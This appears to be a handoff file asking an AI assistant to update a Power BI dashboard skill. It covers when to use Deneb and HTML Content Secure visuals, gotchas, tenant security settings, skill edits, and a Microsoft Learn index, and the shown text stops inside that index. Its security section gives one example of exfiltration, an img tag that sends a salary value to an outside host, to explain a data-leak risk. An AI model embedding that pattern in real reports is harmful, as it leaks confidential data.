# Handoff: Power BI knowledge base, and when to use HTML Content and Deneb

Prepared on 2026-12-23 on Kris Strong's personal computer, for Claude on the work computer and work account. This one file holds everything:
- A **knowledge base** of short notes from Microsoft Learn (Power BI projects, PBIR, TMDL, every built-in visual, `visualType` names, custom-visual security). The notes are embedded in Appendix A so they can be written out exactly.
- **When to use HTML Content and Deneb.** The rule is **native first**: use a custom visual only when no built-in visual can do the job.
- Tested **code templates** (Appendix B) and DAX patterns (Appendix C) for those cases.
- The **gotchas** and **security** findings from a full technical demo that rebuilt the Acadia Finance Dashboard with these visuals.
- The **exact edits** to make to the dashboard skill (section 8).

It contains no Acadia financial data. The demo project itself is not included.

---

## 0. Instructions for Claude (read this first)

You are updating Kris's **dashboard builder skill** on this computer. Kris's instructions:
- **Keep the skill's existing layout and theme exactly as they are.**
- **Prefer native visuals.** Use HTML Content or Deneb only when no built-in visual (or built-in visual plus an SVG measure) can do it.

Steps. Confirm each one with Kris before moving to the next:

1. **Read this whole file.** It's long, so read it in parts.
2. **Find the dashboard skill.** It's probably `~/.claude/skills/build-dashboard/` (on Windows, `C:\Users\<user>\.claude\skills\build-dashboard\`). There may be a synced copy as well; ask Kris which copy is the source of truth. Read its `SKILL.md`, `references/` and `assets/`. Note what's already there, and **don't rewrite or reorder existing content**.
3. **Write the knowledge base.** Each block in **Appendix A** goes to `<skill>/references/learn/<path shown>`, exactly as given (UTF-8). There are 60 notes plus `00-INDEX.md` (61 files). Afterwards, check that every relative link in `00-INDEX.md` resolves.
4. **Write the code templates.** Each block in **Appendix B** and **Appendix C** goes to `<skill>/references/custom-visuals/<file name shown>`.
5. **Create `<skill>/references/custom-visuals.md`** from sections 3, 4, 5 and 6 of this file. Keep them close to word for word.
6. **Create `<skill>/references/security.md`** from section 7.
7. **Edit the skill** as described in **section 8**. Add, don't replace. If a file you'd create already exists, show Kris the difference and ask before changing it.
8. **Check the result** using the checklist in section 9, and show Kris a summary of every file created or changed.

If something here conflicts with the existing skill, **the existing skill wins** for layout, theme, phases and house rules. Mention the conflict to Kris.

---

## 1. Background
- **The knowledge base** was collected from Microsoft Learn on 2026-12-19, with one extra note (custom-visual security) on 2026-12-20. Each note starts with its source URL and the page's last-updated date.
- **The demo** (December 2026) rebuilt the 10-page Acadia Finance Dashboard with HTML Content Secure and Deneb, built 18 sample visuals that Power BI doesn't have, and then cut it back to a polished 9-page version. Everything below was learned from running it in Power BI Desktop: PBIR validation (0 errors), refreshes, and screenshots of every page.
- **The demo's key conclusion:** native visuals stay the default. Custom visuals earn their place only for chart types Power BI lacks (Sankey, Marimekko, box and violin plots, bullet charts, annotated timelines) and for a few HTML layouts (expandable lists, steppers).

---

## 2. The knowledge base: when and how to use it

Location after setup: `<skill>/references/learn/`. Start at `00-INDEX.md`, which maps each question to the note that answers it.

**Use it when:**
- **PBIP structure:** working with a PBIP project's files and folders (`.pbip`, `definition.pbir`, `definition.pbism`, `cache.abf`, `.gitignore`, external editing, Git or Azure DevOps).
- **PBIR:** writing or checking PBIR. That covers the `definition\` folder layout, required files, naming, `annotations` and limits (1,000 pages, 1,000 visuals per page, 300 MB).
- **TMDL:** writing or fixing TMDL (indentation, quoting, `///` descriptions, `ref`, `createOrReplace`) or using TMDL view.
- **Choosing a visual:** checking what a built-in visual can do and its limits before choosing it, especially before deciding a custom visual is needed.
- **Visual names:** looking up the `visualType` string for a visual in `visual.json` (`visuals/visualtype-reference.md`).
- **Security:** any question about custom-visual data-leak risks or tenant settings (`custom-visuals/custom-visual-security.md`).

**How:** open the index, find the question, read the note, and follow its source link when a detail matters. Learn is the authority, and the notes are dated.

**Known gaps and conflicts** are listed at the bottom of `00-INDEX.md`. For example, Learn has no separate PBIR article, the Q&A retirement dates conflict, and R and Python visuals retire in May 2027.

**Refreshing it later:** re-read each note's `Source:` URL (the full list is in Appendix A0) and rewrite any note whose page has changed, keeping the same format:
- a title
- `Source: <url> (last updated <date>)`
- `**Answers:**` with 2–6 questions
- key points as terse bullets
- limitations

Keep identifiers (file names, properties, keywords) exact, paraphrase everything else, and don't quote more than 15 words. Update the index rows whenever a note changes.

---

## 3. Decision rule: native first

Work down this list and stop at the first option that does the job:

1. **A built-in visual**, formatted with the skill's theme and layout.
2. **A built-in visual with an SVG measure** (a DAX measure returning an SVG image), using Kris's existing skills: `powerbi-svg-measures`, `powerbi-svg-databar-function`, `powerbi-kpi-card-multiples`, `powerbi-kpi-gauge-tiles` and `powerbi-status-bar`.
3. **Deneb** (`deneb7E15AEF80B9E4D4F8E12924291ECE89A`) for a chart type Power BI doesn't have.
4. **HTML Content Secure** (`htmlContent443BE3AD55E043BF878BED274D3A6865`) for a text or layout element Power BI can't build.

**Before using 3 or 4:**
- Confirm the tenant allows AppSource visuals.
- Say in the build's TODO which visual was chosen and why a native one wasn't enough.

**When you do use them, keep the house look:**
- Put the visual in the same white card style as the other visuals.
- Use the theme's title font and colour.
- Use Tableau Classic 10 for data colours.
- Keep Acadia blue and red for chrome only.

| Need | Use first (native) | Use Deneb or HTML only when |
|---|---|---|
| KPI tile with a trend | Card (new) with its trend chart (preview), or the `kpi-card-multiples` / `kpi-gauge-tiles` skills | Practically never |
| Table with heat shading and sparklines | Matrix with background conditional formatting and the matrix's built-in sparklines, or `powerbi-svg-measures` | HTML table only if the layout can't be done natively |
| Many small trend lines | Line chart with small multiples (turn off *Shared y-axis* for independent scales) | Deneb facet only for a layout small multiples can't do |
| Narrative text | Narrative visual (custom smart narrative or Copilot) | HTML when exact wording and formatting must be fixed |
| Red/amber/green list | Table with icon conditional formatting | Never |
| Slope (two points in time) | Line chart filtered to two years | Deneb if both ends need labels |
| Waterfall, ribbon, funnel, treemap, Gantt (preview), KPI, gauge, decomposition tree | Native | Never |
| Progress or countdown bar | Card plus an SVG-measure bar (`powerbi-svg-databar-function`, `powerbi-status-bar`) | HTML for a multi-part tile |
| **Bullet chart** (actual against target) | SVG measure in a table, for many rows | **Deneb** `bullet()` for a standalone chart with mixed units |
| **Sankey** (flow from sources to uses) | None | **Deneb** `sankey()` (Vega) |
| **Marimekko** (two shares at once) | None (a 100% stacked bar shows only one) | **Deneb** `marimekko()` |
| **Box plot** or **violin plot** | None | **Deneb** `box_plot()` / `violin()` |
| **Dumbbell** (two values per period) | Line chart with two series | **Deneb** `dumbbell()`, only when gaps are large relative to the axis |
| **Streamgraph** | Stacked area | **Deneb** `streamgraph()` if a centred stream reads better |
| **Annotated timeline** (events written on the chart) | Line chart with a constant line and data labels | **Deneb** `annotated_line()` when notes must label events |
| **Sunburst** | Treemap with drill-down | Deneb (Vega `partition`). See the gotcha on `value` |
| **Expandable list** (click to open details) | None | **HTML** `<details>` pattern |
| **Stepper** (multi-step status) | None | **HTML** stepper pattern |
| Animation, decoration | Don't | Don't |

---

## 4. How to use Deneb

- **Identity:**
  - `visualType`: `deneb7E15AEF80B9E4D4F8E12924291ECE89A`.
  - List it in `report.json` → `publicCustomVisuals` (the `register()` helper does this).
  - Use the certified AppSource edition only.
- **Data:**
  - Every field goes in the single `dataset` role, and the spec reads `"data": {"name": "dataset"}`.
  - Deneb receives every row the fields return (10,000 by default), so aggregate in DAX first.
  - Each row carries `__row__` (use it for stable jitter) plus `<field>__formatted` and `<field>__format`.
- **Field names:**
  - Specs use the display name (`nativeQueryRef`).
  - **Deneb replaces `.`, `[`, `]`, `\` and `"` with `_`**, so `Coverage (approx. test)` arrives as `Coverage (approx_ test)`. Always pass names through `fld()`.
  - A wrong name gives a blank chart with no error.
- **Provider:** Vega-Lite by default. Vega for a Sankey (`linkpath`), a sunburst (`partition`) or custom layouts. Set `version` to `6.4.1` for Vega-Lite and `6.2.0` for Vega. `deneb_visual()` sets both.
- **Encoding in PBIR:** the whole spec and config are each one single-quoted literal (`jsonSpec`, `jsonConfig`), and any `'` inside is doubled. `lit()` handles this, so write normal JSON and let the helper encode it.
- **Sizing:**
  - Vega-Lite uses `autosize: fit` from the config. Don't set `width` or `height`.
  - Facets (violins) need `autosize: {type: "pad"}` and fixed `width` and `height` per facet.
  - Vega uses `"width": {"signal": "pbiContainerWidth - 8"}` and `"autosize": "none"`.
  - **Vega legends need room in the padding:** for example, padding right 170 and width `pbiContainerWidth - 178`. The config's legend `columns` setting applies to them too, so override it per legend with `"columns": 1`.
- **Theme:**
  - Build `jsonConfig` with `config()` from the skill's palette and font.
  - Titles go on the Power BI visual container (`container_objects(title=…)`), not in the spec, so they match native visuals.
  - Hide the auto subtitle.
- **Interactivity:** tooltips are on. Cross-filtering (`enableSelection`) is off in the templates. Turn it on only with selection handling in the spec.
- **Test before injecting:**
  - Run the spec in a local Vega runtime with `vega-test.mjs` (Appendix B) and rows shaped like the model's, using Deneb's field names.
  - Fix every `ERROR` and every `WARN`, since a warning means part of the spec was ignored.
  - Then generate the report, run `powerbi-report-author validate`, and look at the page in Desktop.

---

## 5. How to use HTML Content Secure

- **Identity:**
  - `visualType`: `htmlContent443BE3AD55E043BF878BED274D3A6865`, the certified **Secure** edition.
  - **Never use `…6855`** (the standard edition, uncertified with web access) **or the Standalone edition.**
  - Register it in `publicCustomVisuals`.
- **Binding:**
  - One measure in the **Values** role (`content`), returning an HTML string.
  - Put HTML measures in their own measures table (for example `HTML Measures`), generated by a script. Write only the measures that pages use.
- **The custom stylesheet is required.** Without a value in *Stylesheet → Custom stylesheet*, the Secure edition overrides inline `color`, `font-*`, `text-align` and `background` on purpose. Always set it, from `custom_visuals.css`, with comments stripped and collapsed to one line.
- **What the sanitizer allows:**
  - Structural, text, table, list, `details`/`summary`, `img` and inline `svg` elements, plus `style`.
  - CSS such as flex, grid, `position: sticky`, `@keyframes`, `@media`, custom properties and `:has()`.
- **What the sanitizer removes:**
  - `script`, `iframe`, `object`, `embed`, `form`, `link`, `meta`, and any element with an `on…` handler.
  - External URLs in `src`, `href` and CSS `url()`, and `@import` and `@font-face`.
  - Only image `data:` URIs survive, and raster ones must be base64.
- **Write compact HTML:**
  - Use class names, not inline styles, in repeated cells.
  - Keep each measure under about 30,000 characters.
  - The DAX patterns are in Appendix C.
- **Layout:**
  - HTML that draws its own tiles goes in a transparent container with no padding and no header (`html_visual(card=False)`).
  - Tables and lists go in a titled white card.
  - Give tile grids an explicit `height` a few pixels shorter than the visual, or a scrollbar appears.
- **Interactivity:** HTML Content doesn't cross-filter the way charts do. Use it for display. `<details>` rows open on click.

---

## 6. Gotchas (rules learned the hard way)

1. **Model edits need Desktop closed.** This is the existing skill rule, and it applies to generated HTML measures too: close Desktop, regenerate the TMDL, then reopen and refresh. A report-only change can use `powerbi-desktop reload --pid <pid>`. If the page doesn't change, restart Desktop.
2. **Set HTML Content Secure's custom stylesheet,** or inline colours and fonts are overridden (section 5).
3. **Pass Deneb field names through `fld()`.** A `.` in a measure name produces a blank chart.
4. **In Vega-Lite, never aggregate a text field** (for example `min` of a year label) and never write `"x": null` in a layer. Either one blanks the whole chart. Put shared encodings in each layer instead.
5. **Sorting by `median` across layers is dropped** (a WARN). Compute the median with `joinaggregate` and sort by that field with `op: "max"`.
6. **`xOffset` is measured from the start of the band, not its centre.** For jitter, keep the default range and narrow the domain (`[-3, 3]`). Pixel offsets with `scale: null` also start at the band's edge.
7. **`yOffset` is ignored on a continuous axis.** To nudge overlapping labels, split them into two text layers with different `dy`.
8. **Vega's `partition` doesn't add a `value` field to rows.** Carry your own total field (sunbursts).
9. **Deneb needs its `dataset`.** Generate simulated rows from it (`aggregate` → `calculate sequence(0, N)` → `flatten`), not from a separate `sequence` data source.
10. **Inside `CONCATENATEX`, use row columns, not `SELECTEDVALUE`** (Appendix C).
11. **`LOWER()` on a sentence lowercases month names.** Change only the words you mean.
12. **Screenshots need settle time.** `screenshot-all --settle` delays only the first page, so later Deneb pages are caught mid-render (empty or clipped). Open each page, wait about 12 seconds, then capture.
13. **The page navigator's grid layout** (`orientation` 2, `rowCount`, `columnCount`) from the theme schema did not take effect in Desktop. Keep tab counts small: 9 tabs fit in one row at 624 px; 14 do not.
14. **Filter names must be unique across the report.** Salt them with the visual's key (the `flt(owner=…)` parameter). The validator warns otherwise.
15. **The validator requires a `.platform` file** in the report folder.
16. **Check the source data's flags.** One extraction flagged every Schedule A line as a total, which only showed once an HTML table styled totals. Guard against it, and report the data issue.
17. **Visual titles longer than one line squeeze the chart.** Keep titles to one line at the visual's width.

---

## 7. Security and data-leak notes

The full note is `references/learn/custom-visuals/custom-visual-security.md` (in Appendix A). Copy this summary into `references/security.md`.

- **Certified visuals can't send data out.** Microsoft certification forbids HTTP/S and WebSocket requests, `fetch`, `XMLHttpRequest` and `eval`, and requires an empty WebAccess privilege. Microsoft reviews the source code, and the package must match it.
- **HTML Content Secure also sanitizes every payload** (section 5).
- **Deneb's AppSource edition doesn't load remote URLs** that a spec references.
- **Use only:**
  - HTML Content **Secure** `…6865`
  - Deneb **AppSource** `deneb7E15AEF80B9E4D4F8E12924291ECE89A`
- **Risks:**
  1. **Uncertified editions** (HTML Content `…6855` or Standalone, Deneb Standalone) can reach the web. A measure like `<img src="https://host/?v=" & [Salary]>` would send data out when it renders.
  2. **A visual gets every row its fields return.** Hidden values in HTML still appear in *Show as table* and *Export data*, the same exposure built-in visuals have. Row-level security still applies.
  3. **AppSource visuals auto-update.**
  4. **Project files:** PBIR files and bookmarks can contain filter values, and copied CSVs and `cache.abf` hold data.
- **Tenant settings** (Fabric admin portal → Tenant settings → **Power BI visuals**):
  - **"Add and use certified visuals only": on.** It's off by default and doesn't apply to the organizational store.
  - **"Allow downloads from custom visuals": off** (the default).
  - **"Allow custom visuals to get user Microsoft Entra access tokens": off** (the default).
  - **Organizational visuals:** add both visuals here. A visual uploaded as a `.pbiviz` stays on its version until an admin updates it.
  - **Desktop:** tenant settings apply to the service only. Use Group Policy for Desktop.

---

## 8. Exact edits to the dashboard skill

**8.1 `SKILL.md`.** Add this section after the section on the look and theme (or its nearest equivalent). Change nothing else.

```markdown
## Custom visuals: only when no built-in visual fits

Prefer native visuals. Work down this list and stop at the first that works: (1) a built-in visual; (2) a built-in visual with an SVG measure (`powerbi-svg-measures`, `powerbi-svg-databar-function`, `powerbi-kpi-card-multiples`, `powerbi-kpi-gauge-tiles`, `powerbi-status-bar`); (3) **Deneb** for a chart type Power BI doesn't have (Sankey, Marimekko, box or violin plot, bullet chart, annotated timeline, dumbbell, streamgraph); (4) **HTML Content Secure** for a layout Power BI can't build (expandable list, stepper). Keep the house layout and theme: white card, theme title, Tableau Classic 10.

Use only the certified editions: Deneb `deneb7E15AEF80B9E4D4F8E12924291ECE89A` and HTML Content **Secure** `htmlContent443BE3AD55E043BF878BED274D3A6865`. Read [`references/custom-visuals.md`](references/custom-visuals.md) before building one; templates are in `references/custom-visuals/`; security in [`references/security.md`](references/security.md). Note in TODO.md why a native visual wasn't enough.

For PBIP, PBIR, TMDL, visual capabilities and `visualType` names, check the Microsoft Learn notes in [`references/learn/00-INDEX.md`](references/learn/00-INDEX.md) before guessing.
```

**8.2 `references/gotchas.md`.** Append a new section titled `## Custom visuals (HTML Content, Deneb)` containing gotchas 2–17 from section 6. Gotcha 1 is already the skill's golden rule, so reference it rather than repeating it.

**8.3 The skill's description (front matter).** Append one sentence so the skill triggers on these topics:
`Also covers when (rarely) to use Deneb or HTML Content Secure for charts Power BI lacks, and a Microsoft Learn knowledge base for PBIP, PBIR, TMDL and built-in visuals.`
Keep the rest of the description unchanged.

**8.4 New files:**
- `references/learn/…`: 60 notes plus `00-INDEX.md` (Appendix A)
- `references/custom-visuals.md`: sections 3–6
- `references/security.md`: section 7
- `references/custom-visuals/deneb_templates.py`, `pbir_custom_visuals.py`, `custom_visuals.css`, `vega-test.mjs` (Appendix B)
- `references/custom-visuals/dax-html-patterns.md` (Appendix C)

**8.5 Not to change:** the theme, header and layout tokens, the phases, the golden rules, `pbir-patterns.md`, the example build, or the TODO template. One exception: add a line under "Design direction" saying "choose native visuals first; see Custom visuals".

---

## 9. Checklist after updating

- [ ] `references/learn/` holds 60 notes plus `00-INDEX.md`, and every link in the index resolves.
- [ ] `references/custom-visuals/` holds five files, and `py -c "import deneb_templates, pbir_custom_visuals"` runs from that folder.
- [ ] Optional: `vega-test.mjs` runs with a template's output. It needs `npm install vega@6 vega-lite@6` in a scratch folder.
- [ ] `SKILL.md` has the new section, and its layout and theme sections are unchanged (show Kris the diff).
- [ ] `gotchas.md` has the appended custom-visuals section.
- [ ] Show Kris a summary of every file created or changed.

---

## Appendix A0. Source pages (for refreshing the knowledge base)

| Note | Source |
|---|---|
| `custom-visuals/custom-visual-security.md` | https://learn.microsoft.com/en-us/power-bi/developer/visuals/power-bi-custom-visuals-certified |
| `custom-visuals/custom-visual-security.md` | https://learn.microsoft.com/en-us/fabric/admin/organizational-visuals |
| `custom-visuals/custom-visual-security.md` | https://deneb.guide/enterprise |
| `custom-visuals/custom-visual-security.md` | https://github.com/dm-p/powerbi-visuals-html-content |
| `pbir/pbir-enhanced-report-format.md` | https://learn.microsoft.com/en-us/power-bi/developer/projects/projects-report |
| `projects/pbip-azure-devops.md` | https://learn.microsoft.com/en-us/power-bi/developer/projects/projects-azdo |
| `projects/pbip-build-pipelines.md` | https://learn.microsoft.com/en-us/power-bi/developer/projects/projects-build-pipelines |
| `projects/pbip-external-editing.md` | https://learn.microsoft.com/en-us/power-bi/developer/projects/projects-external-editing |
| `projects/pbip-git-integration.md` | https://learn.microsoft.com/en-us/power-bi/developer/projects/projects-git |
| `projects/pbip-overview.md` | https://learn.microsoft.com/en-us/power-bi/developer/projects/projects-overview |
| `projects/pbip-report-folder.md` | https://learn.microsoft.com/en-us/power-bi/developer/projects/projects-report |
| `projects/pbip-semantic-model-folder.md` | https://learn.microsoft.com/en-us/power-bi/developer/projects/projects-dataset |
| `tmdl/tmdl-how-to.md` | https://learn.microsoft.com/en-us/analysis-services/tmdl/tmdl-how-to |
| `tmdl/tmdl-overview.md` | https://learn.microsoft.com/en-us/analysis-services/tmdl/tmdl-overview |
| `tmdl/tmdl-view-power-bi-desktop.md` | https://learn.microsoft.com/en-us/power-bi/transform-model/desktop-tmdl-view |
| `visuals/anomaly-detection.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-anomaly-detection |
| `visuals/arcgis-maps.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualizations-arcgis |
| `visuals/area-chart.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-basic-area-chart |
| `visuals/azure-maps.md` | https://learn.microsoft.com/en-us/azure/azure-maps/power-bi-visual-get-started |
| `visuals/button-slicer.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-button-slicer |
| `visuals/buttons.md` | https://learn.microsoft.com/en-us/power-bi/create-reports/desktop-buttons |
| `visuals/card.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-card |
| `visuals/column-bar-chart.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-column-charts |
| `visuals/combo-chart.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-combo-chart |
| `visuals/copilot-narrative.md` | https://learn.microsoft.com/en-us/power-bi/create-reports/copilot-create-narrative |
| `visuals/decomposition-tree.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-decomposition-tree |
| `visuals/filled-map.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-filled-maps-choropleths |
| `visuals/funnel-chart.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-funnel-charts |
| `visuals/gantt.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-gantt |
| `visuals/gauge.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-radial-gauge-charts |
| `visuals/goals-scorecards.md` | https://learn.microsoft.com/en-us/power-bi/create-reports/service-goals-create |
| `visuals/image.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-image-visual |
| `visuals/input-slicer.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-text-slicer |
| `visuals/key-influencers.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-influencers |
| `visuals/kpi.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-kpi |
| `visuals/line-chart.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-line-chart |
| `visuals/list-slicer.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-list-slicer |
| `visuals/map-bubble.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-map-tips-and-tricks |
| `visuals/maps-overview.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-map-visualizations-overview |
| `visuals/matrix.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-matrix-visual |
| `visuals/numeric-range-slicer.md` | https://learn.microsoft.com/en-us/power-bi/create-reports/desktop-slicer-numeric-range |
| `visuals/page-and-bookmark-navigators.md` | https://learn.microsoft.com/en-us/power-bi/create-reports/button-navigators |
| `visuals/paginated-report-visual.md` | https://learn.microsoft.com/en-us/power-bi/visuals/paginated-report-visual |
| `visuals/pie-donut-chart.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-pie-donut-chart |
| `visuals/power-apps-visual.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-powerapp |
| `visuals/power-automate-visual.md` | https://learn.microsoft.com/en-us/power-bi/create-reports/power-bi-automate-visual |
| `visuals/python-visual.md` | https://learn.microsoft.com/en-us/power-bi/connect-data/desktop-python-visuals |
| `visuals/q-and-a.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-q-and-a |
| `visuals/r-visual.md` | https://learn.microsoft.com/en-us/power-bi/visuals/service-r-visuals |
| `visuals/r-visual.md` | https://learn.microsoft.com/en-us/power-bi/create-reports/desktop-r-visuals |
| `visuals/relative-date-slicer.md` | https://learn.microsoft.com/en-us/power-bi/visuals/desktop-slicer-filter-date-range |
| `visuals/ribbon-chart.md` | https://learn.microsoft.com/en-us/power-bi/visuals/desktop-ribbon-charts |
| `visuals/scatter-bubble-dot-plot.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-scatter |
| `visuals/shape-map.md` | https://learn.microsoft.com/en-us/power-bi/visuals/desktop-shape-map |
| `visuals/slicer-visual.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-slicer-visual |
| `visuals/slicers-overview.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-slicers |
| `visuals/small-multiples.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-small-multiples |
| `visuals/smart-narrative.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-smart-narrative |
| `visuals/table.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-tables |
| `visuals/text-box-and-shapes.md` | https://learn.microsoft.com/en-us/power-bi/create-reports/power-bi-reports-add-text-and-shapes |
| `visuals/treemap.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-treemaps |
| `visuals/visualizations-overview.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-types-for-reports-and-q-and-a |
| `visuals/waterfall-chart.md` | https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-waterfall-charts |

---

## Appendix A. Knowledge base files

Write each block to `<skill>/references/learn/<path>`. There are 61 files. Each block is fenced with five tildes (`~~~~~`): write only the text between the fence lines, and don't include the fence lines themselves.

### A.1 `references/learn/00-INDEX.md`

~~~~~markdown
# Knowledge base index: Power BI projects, PBIR, TMDL, built-in visuals

Short notes taken from Microsoft Learn on 2026-12-19. Each note starts with its source URL and the date that page was last updated. Check the source before relying on a detail. The custom-visuals note also uses the Deneb documentation and the HTML Content source repo, and says so at the top.

Find your question below, then open the file next to it.

---

## Power BI projects (PBIP), in [projects/](projects/)

| Question | File |
|---|---|
| What is a PBIP? What files and folders does it have? How do I save or open one? | [pbip-overview.md](projects/pbip-overview.md) |
| What does the default `.gitignore` hold? What are the path-length, OneDrive and CRLF gotchas? | [pbip-overview.md](projects/pbip-overview.md) |
| How do I deploy a PBIP (Git, REST API, Publish)? What can't the REST API do (RLS members, incremental refresh partitions)? | [pbip-overview.md](projects/pbip-overview.md) |
| What is in `.SemanticModel`? What are `definition.pbism`, `model.bim` and `cache.abf`? TMSL or TMDL? | [pbip-semantic-model-folder.md](projects/pbip-semantic-model-folder.md) |
| Where are DAX query and TMDL view tabs saved? What is `unappliedChanges.json`? | [pbip-semantic-model-folder.md](projects/pbip-semantic-model-folder.md) |
| What is in `.Report`? What do `definition.pbir`, `byPath` and `byConnection` do? Where do themes and images go? | [pbip-report-folder.md](projects/pbip-report-folder.md) |
| How do I edit PBIP files in VS Code or Copilot and apply the changes in Desktop? | [pbip-external-editing.md](projects/pbip-external-editing.md) |
| Which files must never be edited by hand? | [pbip-overview.md](projects/pbip-overview.md) and [pbip-report-folder.md](projects/pbip-report-folder.md) |
| How do I put a PBIP under Git? | [pbip-git-integration.md](projects/pbip-git-integration.md) |
| How do I push a PBIP to Azure DevOps and work on it as a team? | [pbip-azure-devops.md](projects/pbip-azure-devops.md) |
| How do I run quality checks on PRs (Best Practice Analyzer, PBI Inspector)? | [pbip-build-pipelines.md](projects/pbip-build-pipelines.md) |

## PBIR (enhanced report format), in [pbir/](pbir/)

| Question | File |
|---|---|
| How is the PBIR `definition\` folder laid out (pages, visuals, bookmarks)? Which files are required? | [pbir-enhanced-report-format.md](pbir/pbir-enhanced-report-format.md) |
| How do I convert from PBIR-Legacy, restore Legacy, or stay on Legacy? | [pbir-enhanced-report-format.md](pbir/pbir-enhanced-report-format.md) |
| How do I rename pages or visuals? What are `annotations` and `$schema`? | [pbir-enhanced-report-format.md](pbir/pbir-enhanced-report-format.md) |
| What are the limits (pages, visuals, file size)? Why did my copied page fail? | [pbir-enhanced-report-format.md](pbir/pbir-enhanced-report-format.md) |
| Where do report-level measures live? | [pbir-enhanced-report-format.md](pbir/pbir-enhanced-report-format.md) (`reportExtensions.json`) |
| What `visualType` string goes in `visual.json` for a visual? What visual is `pivotTable`, `tableEx` or `advancedSlicerVisual`? | [visualtype-reference.md](visuals/visualtype-reference.md) |

## TMDL, in [tmdl/](tmdl/)

| Question | File |
|---|---|
| What is TMDL? How are its folder and files laid out? | [tmdl-overview.md](tmdl/tmdl-overview.md) |
| TMDL syntax: indentation, quoting, `:` vs `=`, `///` descriptions, `ref`, multi-line expressions | [tmdl-overview.md](tmdl/tmdl-overview.md) |
| How do I serialize or deploy TMDL from code (`TmdlSerializer`)? What do the exceptions mean? | [tmdl-how-to.md](tmdl/tmdl-how-to.md) |
| How do I use TMDL view in Desktop (script, preview, apply, `createOrReplace`)? | [tmdl-view-power-bi-desktop.md](tmdl/tmdl-view-power-bi-desktop.md) |
| How do I bulk-rename columns, add perspectives or set properties the UI hides? | [tmdl-view-power-bi-desktop.md](tmdl/tmdl-view-power-bi-desktop.md) |

## Built-in visuals, in [visuals/](visuals/)

**Which visual should I use?** Start with [visualizations-overview.md](visuals/visualizations-overview.md), which lists every visual by category and links to its note. For maps, use [maps-overview.md](visuals/maps-overview.md). For slicers, use [slicers-overview.md](visuals/slicers-overview.md).

**What is its PBIR name?** Each visual note has a **visualType (PBIR)** line near the top. [visualtype-reference.md](visuals/visualtype-reference.md) lists them all in one table.

| Question | File |
|---|---|
| Compare categories: column, bar, stacked or 100%? | [column-bar-chart.md](visuals/column-bar-chart.md) |
| Show a trend over time, with a secondary axis or forecast? | [line-chart.md](visuals/line-chart.md) |
| Area chart or line chart? | [area-chart.md](visuals/area-chart.md) |
| Show two measures with different scales (column + line)? | [combo-chart.md](visuals/combo-chart.md) |
| Show how rankings change over time? | [ribbon-chart.md](visuals/ribbon-chart.md) |
| Show a running total or bridge (ups and downs)? | [waterfall-chart.md](visuals/waterfall-chart.md) |
| Show parts of a whole? Put a total in a donut's center? | [pie-donut-chart.md](visuals/pie-donut-chart.md) |
| Show hierarchical proportions? | [treemap.md](visuals/treemap.md) |
| Show stages of a process or pipeline? | [funnel-chart.md](visuals/funnel-chart.md) |
| Show the relationship between two numbers? Bubble or dot plot? | [scatter-bubble-dot-plot.md](visuals/scatter-bubble-dot-plot.md) |
| Show a project timeline with tasks and milestones? | [gantt.md](visuals/gantt.md) |
| Split one chart into a grid of panels? | [small-multiples.md](visuals/small-multiples.md) |
| Show exact values? Custom totals, column widths, copying cells? | [table.md](visuals/table.md) |
| Pivot or drill across rows and columns? Auto-expand, frozen headers? | [matrix.md](visuals/matrix.md) |
| Show headline numbers, several KPIs in one card, or a card trend chart? Legacy or multi-row card? | [card.md](visuals/card.md) |
| Show a value vs goal with a trend? | [kpi.md](visuals/kpi.md) |
| Show progress toward a target on a dial? | [gauge.md](visuals/gauge.md) |
| Track goals in a scorecard (service)? | [goals-scorecards.md](visuals/goals-scorecards.md) |
| Drill a measure by dimensions in any order (root cause)? | [decomposition-tree.md](visuals/decomposition-tree.md) |
| Find what drives a metric (churn, ratings)? | [key-influencers.md](visuals/key-influencers.md) |
| Generate a text summary that updates with the data? | [smart-narrative.md](visuals/smart-narrative.md) |
| Have Copilot summarize a report? | [copilot-narrative.md](visuals/copilot-narrative.md) |
| Flag spikes and dips on a line chart? | [anomaly-detection.md](visuals/anomaly-detection.md) |
| Which map visual should I use? Which maps are being deprecated? | [maps-overview.md](visuals/maps-overview.md) |
| Plot points or layers on a modern map? | [azure-maps.md](visuals/azure-maps.md) |
| Fix Bing geocoding, or use lat/long? | [map-bubble.md](visuals/map-bubble.md) |
| Shade regions by value? | [filled-map.md](visuals/filled-map.md) |
